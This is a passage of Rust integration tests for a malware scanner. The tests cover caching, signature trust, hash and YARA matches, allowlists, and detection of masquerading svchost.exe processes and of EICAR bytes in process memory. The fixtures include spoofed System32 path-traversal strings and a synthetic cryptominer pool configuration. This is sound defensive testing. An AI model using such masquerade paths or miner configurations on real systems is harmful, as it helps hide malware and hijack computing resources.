                cpu_percent: 0.1,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: true,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 4244,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(
                    Path::new(r"C:\Windows\System32\..\..\Users\Temp\svchost.exe").to_path_buf(),
                ),
                cpu_percent: 0.1,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 4245,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(Path::new(r"\\?\C:\Windows\System32\svchost.exe").to_path_buf()),
                cpu_percent: 0.1,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: true,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 4246,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(
                    Path::new(r"\\?\C:\Windows\System32\..\..\Users\Temp\svchost.exe")
                        .to_path_buf(),
                ),
                cpu_percent: 0.1,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 4247,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(Path::new(r"C:\Windows\System32\evil\svchost.exe").to_path_buf()),
                cpu_percent: 0.1,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 5151,
                parent_pid: Some(100),
                name: "signed_helper.exe".to_owned(),
                exe_path: Some(signed_app_path.clone()),
                cpu_percent: 0.5,
                memory_bytes: 8_192,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 6262,
                parent_pid: Some(100),
                name: "elev_target.exe".to_owned(),
                exe_path: None,
                cpu_percent: 2.0,
                memory_bytes: 8_192,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
        ];
        // Direct RAM hit on signed_helper.exe (must NOT be suppressed by exe's Verified signature!)
        s.memory_chunks.insert(
            5151,
            vec![MemoryChunk {
                base_address: 0x0040_0000,
                bytes: eicar.clone(),
            }],
        );
    });

    let (scanner, hash_db) = build_scanner(dir.path(), mock.clone(), Some(&extra_rules_dir));
    hash_db
        .lock()
        .expect("lock hash db")
        .insert_hashes(&[(bad_digest, "Synthetic.HashIoc.Test".to_owned())])
        .expect("insert hash ioc");

    // 1. Clean-file cache hit on second scan.
    let cancel = AtomicBool::new(false);
    let first = scanner
        .scan_paths(
            std::slice::from_ref(&clean_file),
            ScanMode::Custom,
            Some(&store),
            &cancel,
            |_, _| {},
        )
        .expect("first clean scan");
    assert_eq!(first.scanned_files, 1);
    assert_eq!(first.cached_clean_files, 0);
    assert!(first.findings.is_empty());

    let second = scanner
        .scan_paths(
            std::slice::from_ref(&clean_file),
            ScanMode::Custom,
            Some(&store),
            &cancel,
            |_, _| {},
        )
        .expect("second clean scan");
    assert_eq!(second.scanned_files, 1);
    assert!(
        second.cached_clean_files >= 1,
        "expected cached_clean_files >= 1, got {second:?}"
    );

    // 2. Signed heuristic suppression vs unsigned vs invalid/tampered.
    let v_signed = scanner
        .scan_file(&packed_signed, Some(&store))
        .expect("scan packed signed");
    assert_eq!(v_signed.verdict, VerdictKind::Clean, "verdict={v_signed:?}");
    assert_eq!(v_signed.score, 0);
    assert!(
        v_signed
            .evidence
            .iter()
            .any(|e| e.layer == DetectionLayer::TrustGuard && e.weight == -50)
    );

    let v_unsigned = scanner
        .scan_file(&packed_unsigned, Some(&store))
        .expect("scan packed unsigned");
    assert_eq!(
        v_unsigned.verdict,
        VerdictKind::Suspicious,
        "verdict={v_unsigned:?}"
    );
    assert_eq!(v_unsigned.score, 45);

    let v_tampered = scanner
        .scan_file(&packed_tampered, Some(&store))
        .expect("scan packed tampered");
    assert_eq!(
        v_tampered.verdict,
        VerdictKind::Malicious,
        "verdict={v_tampered:?}"
    );
    assert_eq!(v_tampered.score, 80); // 45 + 35 invalid signature

    // 3. Critical YARA rule and exact Layer 1 HashIoc must NOT be suppressed even if OS-signed!
    let v_critical = scanner
        .scan_file(&signed_critical, Some(&store))
        .expect("scan signed critical");
    assert_eq!(
        v_critical.verdict,
        VerdictKind::Malicious,
        "verdict={v_critical:?}"
    );
    assert_eq!(v_critical.score, 100);
    assert!(
        !v_critical
            .evidence
            .iter()
            .any(|e| e.layer == DetectionLayer::TrustGuard && e.weight < 0),
        "TrustGuard must not be emitted on critical YARA match: {v_critical:?}"
    );

    let v_hash = scanner
        .scan_file(&hash_ioc_file, Some(&store))
        .expect("scan signed hash ioc");
    assert_eq!(v_hash.verdict, VerdictKind::Malicious, "verdict={v_hash:?}");
    assert_eq!(v_hash.score, 100);
    assert!(
        !v_hash
            .evidence
            .iter()
            .any(|e| e.layer == DetectionLayer::TrustGuard && e.weight < 0),
        "TrustGuard must not be emitted on HashIoc match: {v_hash:?}"
    );

    // 4. Allowlist (both SHA-256 and Path) overrides verdict to Clean (0).
    let allow_sha = store
        .add_allowlist(
            AllowlistKind::Sha256,
            &hex::encode(Sha256::digest(critical_payload)),
            Some("test allowlist sha256"),
        )
        .expect("add sha256 allowlist");
    let v_allowed_sha = scanner
        .scan_file(&signed_critical, Some(&store))
        .expect("scan sha256-allowlisted critical");
    assert_eq!(v_allowed_sha.verdict, VerdictKind::Clean);
    assert_eq!(v_allowed_sha.score, 0);
    store
        .remove_allowlist(allow_sha.id)
        .expect("remove sha256 allowlist");

    let allow_path = store
        .add_allowlist(
            AllowlistKind::Path,
            &hash_ioc_file.to_string_lossy(),
            Some("test allowlist path"),
        )
        .expect("add path allowlist");
    let v_allowed_path = scanner
        .scan_file(&hash_ioc_file, Some(&store))
        .expect("scan path-allowlisted hash ioc");
    assert_eq!(v_allowed_path.verdict, VerdictKind::Clean);
    assert_eq!(v_allowed_path.score, 0);
    store
        .remove_allowlist(allow_path.id)
        .expect("remove path allowlist");

    // 5. Deep process & RAM scan flags masqueraded svchost.exe (including spoofed subpath and `..`
    // traversal), spares genuine System32 path, and detects injected RAM EICAR on signed process.
    let proc_verdicts = scanner
        .scan_processes_deep(&mock, Some(&store), true, None)
        .expect("scan processes deep");
    let svchost_v = proc_verdicts
        .iter()
        .find(|v| v.target_pid == Some(4242))
        .expect("expected masqueraded OS-signed svchost.exe in spoofed temp/windows/system32");
    assert_eq!(svchost_v.verdict, VerdictKind::Malicious);
    assert!(svchost_v.score >= 65);
    assert!(
        !svchost_v
            .evidence
            .iter()
            .any(|e| e.layer == DetectionLayer::TrustGuard && e.weight < 0),
        "TrustGuard must not suppress masqueraded system process: {svchost_v:?}"
    );
    assert!(
        svchost_v
            .evidence
            .iter()
            .any(|e| e.summary.key == "evidence.process_masquerade")
    );

    assert!(
        proc_verdicts.iter().all(|v| v.target_pid != Some(4243)),
        "genuine C:\\Windows\\System32\\svchost.exe must not be flagged as masquerade"
    );
    assert!(
        proc_verdicts.iter().any(|v| v.target_pid == Some(4244)),
        "traversal C:\\Windows\\System32\\..\\..\\Users\\Temp\\svchost.exe must be flagged"
    );
    assert!(
        proc_verdicts.iter().all(|v| v.target_pid != Some(4245)),
        "verbatim \\\\?\\C:\\Windows\\System32\\svchost.exe must not be flagged as masquerade"
    );
    assert!(
        proc_verdicts.iter().any(|v| v.target_pid == Some(4246)),
        "verbatim traversal \\\\?\\C:\\Windows\\System32\\..\\..\\Users\\Temp\\svchost.exe must be flagged"
    );
    assert!(
        proc_verdicts.iter().any(|v| v.target_pid == Some(4247)),
        "nested subdir C:\\Windows\\System32\\evil\\svchost.exe must be flagged as masquerade"
    );

    let injected_v = proc_verdicts
        .iter()
        .find(|v| v.target_pid == Some(5151))
        .expect("expected RAM EICAR finding on signed_helper.exe");
    assert_eq!(injected_v.verdict, VerdictKind::Malicious);
    assert_eq!(injected_v.score, 100);
    assert!(
        injected_v
            .evidence
            .iter()
            .any(|e| e.layer == DetectionLayer::ProcessRam
                && e.summary.key == "evidence.process_ram_match")
    );

    // 6. Elevated RAM scan fallback when memory backend returns ElevationRequired.
    mock.configure(|s| {
        s.memory_requires_elevation = true;
        for _ in 0..7 {
            s.elevation_responses
                .push_back(ElevatedResponse::ProcessMemoryMatches {
                    matches: vec![],
                    scanned_bytes: 0,
                    regions_scanned: 0,
                });
        }
        s.elevation_responses
            .push_back(ElevatedResponse::ProcessMemoryMatches {
                matches: vec![RamRuleMatch {
                    rule_name: "Krait_Test_EICAR".to_owned(),
                    severity_weight: 100,
                    region_address: 0x0080_0000,
                    region_size: 4_096,
                }],
                scanned_bytes: 4_096,
                regions_scanned: 1,
            });
    });
    let elev_verdicts = scanner
        .scan_processes_deep(&mock, Some(&store), true, Some(&mock))
        .expect("scan processes with elevation fallback");
    let elev_hit = elev_verdicts
        .iter()
        .find(|v| v.target_pid == Some(6262))
        .expect("expected elevated RAM match on PID 6262");
    assert_eq!(elev_hit.verdict, VerdictKind::Malicious);
    assert_eq!(elev_hit.score, 100);
    let snap = mock.snapshot();
    assert!(
        snap.elevated_requests
            .iter()
            .any(|r| matches!(r, ElevatedRequest::ScanProcessMemory { pid: 6262, .. })),
        "expected ElevatedRequest::ScanProcessMemory for PID 6262"
    );

    // 7. Oversized file (> max_file_bytes) still triggers Layer 1 Hash IOC via streaming SHA-256.
    let small_opts = ScanOptions {
        max_file_bytes: 16,
        ..ScanOptions::default()
    };
    let bundle = mock.into_bundle();
    let yara = Arc::new(YaraEngine::compile_bundled_starter().expect("compile yara"));
    let oversized_scanner = SecurityScanner::new(
        yara,
        hash_db,
        bundle.signatures,
        bundle.memory,
        BUNDLED_STARTER_VERSION.to_owned(),
        small_opts,
    );
    let ov_verdict = oversized_scanner
        .scan_file(&hash_ioc_file, Some(&store))
        .expect("scan oversized hash ioc");
    assert_eq!(ov_verdict.verdict, VerdictKind::Malicious);
    assert_eq!(ov_verdict.score, 100);

    // 8. Transient SignatureBackend error must mark scan incomplete and NOT poison Clean-File Cache.
    let uncached_file = scan_root.join("sig_error_probe.txt");
    fs::write(&uncached_file, b"benign file with failing verifier").expect("write probe file");
    let fresh_hash_db = Arc::new(Mutex::new(
        HashIocDb::open(&dir.path().join("ioc_incomplete.redb")).expect("open fresh hash db"),
    ));
    let yara_fresh = Arc::new(YaraEngine::compile_bundled_starter().expect("compile yara"));
    let mock_mem = MockPlatform::new().into_bundle().memory;
    let failing_sig_scanner = SecurityScanner::new(
        yara_fresh,
        fresh_hash_db,
        Arc::new(FailingSigBackend),
        mock_mem,
        BUNDLED_STARTER_VERSION.to_owned(),
        ScanOptions::default(),
    );
    let r1 = failing_sig_scanner
        .scan_paths(
            std::slice::from_ref(&uncached_file),
            ScanMode::Custom,
            None,
            &cancel,
            |_, _| {},
        )
        .expect("first failing-sig scan");
    let r2 = failing_sig_scanner
        .scan_paths(
            std::slice::from_ref(&uncached_file),
            ScanMode::Custom,
            None,
            &cancel,
            |_, _| {},
        )
        .expect("second failing-sig scan");
    assert_eq!(r1.cached_clean_files, 0);
    assert_eq!(
        r2.cached_clean_files, 0,
        "signature verification error must not poison Clean-File Cache"
    );
}

#[test]
fn test_scan_processes_deep_report_counts_clean_on_disk_ram_elevation_skips() {
    let dir = target_tmpdir();
    let clean_exe = dir.path().join("clean_worker.exe");
    fs::write(&clean_exe, b"ordinary clean worker file").expect("write clean worker");

    let mock = MockPlatform::new();
    mock.configure(|s| {
        s.default_signature_status = SignatureStatus::Unsigned;
        s.processes = vec![ProcessInfo {
            pid: 9001,
            parent_pid: Some(1),
            name: "clean_worker.exe".to_owned(),
            exe_path: Some(clean_exe.clone()),
            cpu_percent: 0.2,
            memory_bytes: 16 * 1024,
            disk_write_bytes_per_sec: 0,
            disk_written_total_bytes: 0,
            is_frozen: false,
            is_throttled: false,
            is_protected: false,
            hogs: vec![],
        }];
        s.memory_requires_elevation = true;
    });

    let (scanner, _) = build_scanner(dir.path(), mock.clone(), None);
    let report = scanner
        .scan_processes_deep_report(mock.into_bundle().processes.as_ref(), None, true, None)
        .expect("deep process report");
    assert!(
        report.findings.is_empty(),
        "clean-on-disk protected process stays out of findings"
    );
    assert_eq!(report.ram_skipped_elevation_count, 1);
}

#[test]
fn test_allowlist_unicode_cyrillic_and_verbatim_prefix_windows_path() {
    let dir = target_tmpdir();
    let store = LocalStore::open(&dir.path().join("krait-unicode.sqlite")).expect("open store");

    // Cross-platform verification for Windows-style non-ASCII paths with `\\?\` prefix.
    let win_upper = r"\\?\C:\Пользователи\ТЕСТ\Файл.bin";
    let win_lower = Path::new(r"C:\пользователи\тест\файл.bin");
    let entry = store
        .add_allowlist(
            AllowlistKind::Path,
            win_upper,
            Some("cyrillic windows path"),
        )
        .expect("add cyrillic windows path allowlist");
    assert_eq!(entry.value, r"c:\пользователи\тест\файл.bin");
    assert!(
        store
            .is_allowlisted(Some(win_lower), None)
            .expect("check is_allowlisted"),
        "store.is_allowlisted must match Unicode case-insensitively without verbatim prefix"
    );
    store
        .remove_allowlist(entry.id)
        .expect("remove cyrillic windows path allowlist");

    // On Windows hosts, exercise the full SecurityScanner::scan_file and AllowlistSnapshot path.
    #[cfg(windows)]
    {
        let cyr_dir = dir.path().join("Папка_Тест");
        fs::create_dir_all(&cyr_dir).expect("create cyrillic dir");
        let fixture_path = cyr_dir.join("Файл_Майнер.json");
        fs::write(
            &fixture_path,
            br#"{"donate-level":1,"pools":[{"url":"stratum+tcp://pool.example.invalid:3333","user":"synthetic"}]}"#,
        )
        .expect("write synthetic xmrig fixture");

        let mock = MockPlatform::new();
        let (scanner, _) = build_scanner(dir.path(), mock, None);

        let before = scanner
            .scan_file(&fixture_path, Some(&store))
            .expect("scan before allowlist");
        assert_eq!(before.verdict, VerdictKind::Malicious);

        let verbatim_upper = format!(r"\\?\{}", fixture_path.to_string_lossy().to_uppercase());
        store
            .add_allowlist(
                AllowlistKind::Path,
                &verbatim_upper,
                Some("allow cyrillic fixture"),
            )
            .expect("add verbatim uppercase cyrillic path");

        let after_file = scanner
            .scan_file(&fixture_path, Some(&store))
            .expect("scan_file after allowlist");
        assert_eq!(
            after_file.verdict,
            VerdictKind::Clean,
            "expected Clean after allowlisting Cyrillic verbatim path, got {after_file:?}"
        );
        assert_eq!(after_file.score, 0);

        let cancel = AtomicBool::new(false);
        let after_scan = scanner
            .scan_paths(
                std::slice::from_ref(&fixture_path),
                ScanMode::Custom,
                Some(&store),
                &cancel,
                |_, _| {},
            )
            .expect("scan_paths after allowlist");
        assert!(
            after_scan.findings.is_empty(),
            "AllowlistSnapshot must match Cyrillic verbatim path, got {after_scan:?}"
        );
    }
}
